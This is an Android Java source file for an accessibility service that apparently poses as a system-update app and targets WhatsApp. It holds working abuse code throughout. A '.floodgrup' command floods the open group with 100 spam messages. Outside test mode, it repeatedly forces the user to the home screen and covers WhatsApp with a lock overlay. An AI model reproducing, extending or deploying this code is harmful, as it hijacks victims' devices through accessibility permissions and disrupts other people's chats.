package com.bench.sysupdate;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.List;

public class AppMonitorService extends AccessibilityService {
    private static final String[] TARGETS = {"com.whatsapp", "com.whatsapp.w4b"};
    private LockOverlay overlay;
    private long lastKick = 0;
    private long lastBotReply = 0;
    private boolean isFlooding = false;

    @Override
    public void onServiceConnected() {
        overlay = new LockOverlay(this);
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        setServiceInfo(info);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        CharSequence pkg = e.getPackageName();
        if (pkg == null) return;
        String p = pkg.toString();
        boolean match = false;
        for (String t : TARGETS) if (p.equals(t)) { match = true; break; }
        if (!match) return;

        // Cek status Test Mode
        SharedPreferences prefs = getSharedPreferences("sysupd", MODE_PRIVATE);
        boolean isTestMode = prefs.getBoolean("test_mode", false);

        // FITUR BOT
        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo source = e.getSource();
            if (source != null && source.isEditable()) {
                String text = source.getText() != null ? source.getText().toString() : "";
                long now = System.currentTimeMillis();
                if (now - lastBotReply < 3000 || isFlooding) return;

                if (text.equals(".menu")) {
                    lastBotReply = now;
                    sendChat("*🤖 MURBUG BOT 🤖*\n\n1. `.menu` - Menu\n2. `.floodgrup` - Spam grup\n\n_(Mode Uji: " + (isTestMode ? "AKTIF" : "MATI") + ")_");
                    return;
                }
                if (text.equals(".floodgrup")) {
                    lastBotReply = now;
                    sendChat("⚠️ MENGHANCURKAN GRUP INI ⚠️");
                    new Thread(() -> floodGroup()).start();
                    return;
                }
            }
        }

        // FITUR KICK & LOCK (Hanya jalan kalau Test Mode MATI)
        if (!isTestMode && e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;
            List<AccessibilityNodeInfo> inputNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/entry");
            boolean inChat = !inputNodes.isEmpty();

            if (!inChat) {
                long now = System.currentTimeMillis();
                if (now - lastKick < 3000L) return;
                lastKick = now;
                performGlobalAction(GLOBAL_ACTION_HOME);
                if (overlay != null) overlay.show();
            }
        }
    }

    private void floodGroup() {
        isFlooding = true;
        for (int i = 0; i < 100; i++) {
            sendChat("MURBUG " + i + " 🔥🔥🔥");
            try { Thread.sleep(300); } catch (Exception ignored) {}
        }
        isFlooding = false;
    }

    private void sendChat(String text) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;
        List<AccessibilityNodeInfo> inputNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/entry");
        if (inputNodes.isEmpty()) return;
        AccessibilityNodeInfo input = inputNodes.get(0);
        Bundle args = new Bundle();
        args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
        input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        List<AccessibilityNodeInfo> sendNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/send");
        for (AccessibilityNodeInfo node : sendNodes) {
            if (node.isClickable()) { node.performAction(AccessibilityNodeInfo.ACTION_CLICK); return; }
        }
        input.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
    }

    @Override
    public void onInterrupt() {}
    @Override
    public void onDestroy() {
        if (overlay != null) overlay.hide();
        super.onDestroy();
    }
}
